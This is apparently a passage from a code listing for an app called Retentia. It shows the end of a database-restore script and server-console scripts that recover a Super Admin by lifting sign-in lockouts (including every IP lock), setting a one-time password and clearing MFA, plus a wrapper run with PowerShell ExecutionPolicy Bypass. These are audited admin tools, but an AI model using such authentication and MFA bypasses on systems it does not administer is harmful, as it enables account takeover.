const stamp = new Date().toISOString().replace(/[:.]/g, "-");
const keep = path.join(DATA_DIR, `pre-restore-${stamp}.db`);
console.log(`Will restore ${from}\n  over ${DB_PATH}\n  keeping the current database as ${keep}`);
if (!process.argv.includes("--yes")) { console.log("Dry run: add --yes to restore. Stop the app first."); process.exit(0); }

if (fs.existsSync(DB_PATH)) {
  const cur = new Database(DB_PATH, { fileMustExist: true });
  try { await cur.backup(keep); cur.pragma("wal_checkpoint(TRUNCATE)"); } finally { cur.close(); }
}
for (const ext of ["-wal", "-shm"]) fs.rmSync(DB_PATH + ext, { force: true });
fs.copyFileSync(path.join(from, "retentia.db"), DB_PATH);
if (fs.existsSync(path.join(from, "uploads"))) fs.cpSync(path.join(from, "uploads"), path.join(DATA_DIR, "uploads"), { recursive: true });
const d = new Database(DB_PATH, { readonly: true });
const ok = d.pragma("integrity_check", { simple: true });
d.close();
console.log(`Restored (integrity ${ok}). Start the app again.`);
```

### scripts/recover-superadmin.mjs

66 lines

```js
// OBS-0001: get the Super Admin back in. Runs on the server itself (deliberately impossible from the web).
//
//   node scripts/recover-superadmin.mjs unlock          locked out after wrong passwords: lift the lock now
//   node scripts/recover-superadmin.mjs password        forgot the password: lift any lock + new one-time password
//   node scripts/recover-superadmin.mjs authenticator   lost the phone / authenticator app: lift any lock + new authenticator set-up
//   node scripts/recover-superadmin.mjs all             password and authenticator together
//   add an e-mail at the end if there is more than one Super Admin
//
// Every run signs the Super Admin out everywhere and is written to the Platform Audit Log.
// For non-technical use, run scripts/recover-superadmin.ps1 instead (it asks the questions).
import Database from "better-sqlite3";
import bcrypt from "bcryptjs";
import crypto from "node:crypto";
import path from "node:path";

const BCRYPT_COST = 10; // same as lib/db.ts
const MODES = ["unlock", "password", "authenticator", "all"];
const mode = (process.argv[2] || "").toLowerCase();
const email = (process.argv[3] || "").toLowerCase();
if (!MODES.includes(mode)) {
  console.error(`Choose what to do: ${MODES.join(" | ")}   (see the top of this file)`);
  process.exit(2);
}

const DB_PATH = process.env.RETENTIA_DB_PATH || path.join(process.cwd(), "data", "retentia.db");
const db = new Database(DB_PATH, { fileMustExist: true });
db.pragma("busy_timeout = 5000");
const admins = db.prepare("SELECT id, email FROM users WHERE is_super_admin = 1 ORDER BY id").all();
const sa = email ? admins.find((a) => a.email.toLowerCase() === email) : admins.length === 1 ? admins[0] : null;
if (!sa) {
  console.error(admins.length > 1 && !email
    ? `There is more than one Super Admin; add the e-mail: ${admins.map((a) => a.email).join(", ")}`
    : "No Super Admin found with that e-mail.");
  process.exit(1);
}

const log = db.prepare("INSERT INTO audit_log (scope, tenant_id, actor_id, actor_email, action, details) VALUES ('platform', NULL, ?, ?, ?, ?)");
const out = [];
let oneTime = null;

db.transaction(() => {
  // 1. lift the sign-in lock on this e-mail (wrong-password lock-out lasts 15 minutes otherwise)
  const lock = db.prepare("DELETE FROM login_attempts WHERE key = ?").run(`email:${sa.email.toLowerCase()}`);
  // and any address-wide lock (20 wrong tries from one computer), which would block the Super Admin too
  const ipLocks = db.prepare("DELETE FROM login_attempts WHERE key LIKE 'ip:%'").run();
  out.push(lock.changes || ipLocks.changes ? "Sign-in lock lifted." : "There was no sign-in lock on this account.");

  if (mode === "password" || mode === "all") {
    oneTime = "Reset-" + crypto.randomBytes(6).toString("base64url") + "7!";
    db.prepare("UPDATE users SET password_hash = ?, must_change_password = 1, status = 'active' WHERE id = ?")
      .run(bcrypt.hashSync(oneTime, BCRYPT_COST), sa.id);
    out.push("New one-time password set; you will be asked to choose your own at sign-in.");
  }
  if (mode === "authenticator" || mode === "all") {
    db.prepare("UPDATE users SET mfa_secret = NULL, mfa_enabled = 0, mfa_last_step = NULL WHERE id = ?").run(sa.id);
    out.push("Authenticator removed; the next sign-in shows a new setup key to add to your authenticator app.");
  }
  db.prepare("DELETE FROM sessions WHERE user_id = ?").run(sa.id);
  log.run(sa.id, sa.email, `auth.recovery.${mode}`, `Super Admin recovery from the server console: ${out.join(" ")}`);
})();
db.close();

console.log(`\nSuper Admin: ${sa.email}`);
for (const line of out) console.log("  - " + line);
if (oneTime) console.log(`\n  One-time password:  ${oneTime}\n  (shown once and not saved anywhere: copy it now)`);
console.log("\nOpen the sign-in page and sign in now.\n");
```

### scripts/Recover-Super-Admin.cmd

3 lines

```bat
@echo off
rem Double-click to recover the Retentia Super Admin sign-in (see docs\Super-Admin-Recovery-Guide.md)
powershell -NoProfile -ExecutionPolicy Bypass -File "%~dp0recover-superadmin.ps1"
```

### scripts/recover-superadmin.ps1

26 lines

```powershell
# OBS-0001: Super Admin recovery for non-technical use. Asks what went wrong, then runs
# recover-superadmin.mjs on this machine. Double-click Recover-Super-Admin.cmd to start it.
$ErrorActionPreference = "Stop"
$app = Split-Path -Parent (Split-Path -Parent $MyInvocation.MyCommand.Path)

$node = $null
foreach ($c in @("C:\nodejs\node-v26.15.0-win-x64\node.exe", (Get-Command node -ErrorAction SilentlyContinue).Source)) {
  if ($c -and (Test-Path -LiteralPath $c)) { $node = $c; break }
}
if (-not $node) { Write-Host "Node.js was not found on this computer. Ask your IT contact to run this on the Retentia server."; Read-Host "Press Enter to close"; exit 1 }

Write-Host ""
Write-Host "  Retentia - get the Super Admin back in" -ForegroundColor Cyan
Write-Host "  ---------------------------------------"
Write-Host "  1  I typed the wrong password too many times and I'm locked out"
Write-Host "  2  I forgot my password"
Write-Host "  3  I lost my phone or the authenticator app (Google Authenticator)"
Write-Host "  4  Both: I forgot my password AND lost the authenticator"
Write-Host ""
$pick = Read-Host "  Type 1, 2, 3 or 4 and press Enter"
$mode = @{ "1" = "unlock"; "2" = "password"; "3" = "authenticator"; "4" = "all" }[$pick.Trim()]
if (-not $mode) { Write-Host "  Nothing changed: please run it again and type 1, 2, 3 or 4."; Read-Host "Press Enter to close"; exit 1 }

Set-Location -LiteralPath $app
& $node "scripts\recover-superadmin.mjs" $mode
Read-Host "Press Enter to close"
```

### scripts/reset-superadmin-mfa.mjs

19 lines

```js
// Recovery for a lost authenticator: clears the Super Admin's multi-factor setup so the next sign-in
// shows a new key. Needs shell access to the server (deliberately not possible from the web app).
// Usage: node scripts/reset-superadmin-mfa.mjs [email]
import Database from "better-sqlite3";
import path from "node:path";

const DB_PATH = process.env.RETENTIA_DB_PATH || path.join(process.cwd(), "data", "retentia.db");
const email = (process.argv[2] || "").toLowerCase();
const db = new Database(DB_PATH);
const sa = email
  ? db.prepare("SELECT id, email FROM users WHERE is_super_admin = 1 AND lower(email) = ?").get(email)
  : db.prepare("SELECT id, email FROM users WHERE is_super_admin = 1 LIMIT 1").get();
if (!sa) { console.error("No Super Admin found."); process.exit(1); }
db.prepare("UPDATE users SET mfa_secret = NULL, mfa_enabled = 0, mfa_last_step = NULL WHERE id = ?").run(sa.id);
db.prepare("DELETE FROM sessions WHERE user_id = ?").run(sa.id);
db.prepare("INSERT INTO audit_log (scope, tenant_id, actor_id, actor_email, action, details) VALUES ('platform', NULL, ?, ?, 'auth.mfa.reset', 'Authenticator reset from the server console')")
  .run(sa.id, sa.email);
db.close();
console.log(`Multi-factor sign-in reset for ${sa.email}. The next sign-in will show a new setup key.`);
```
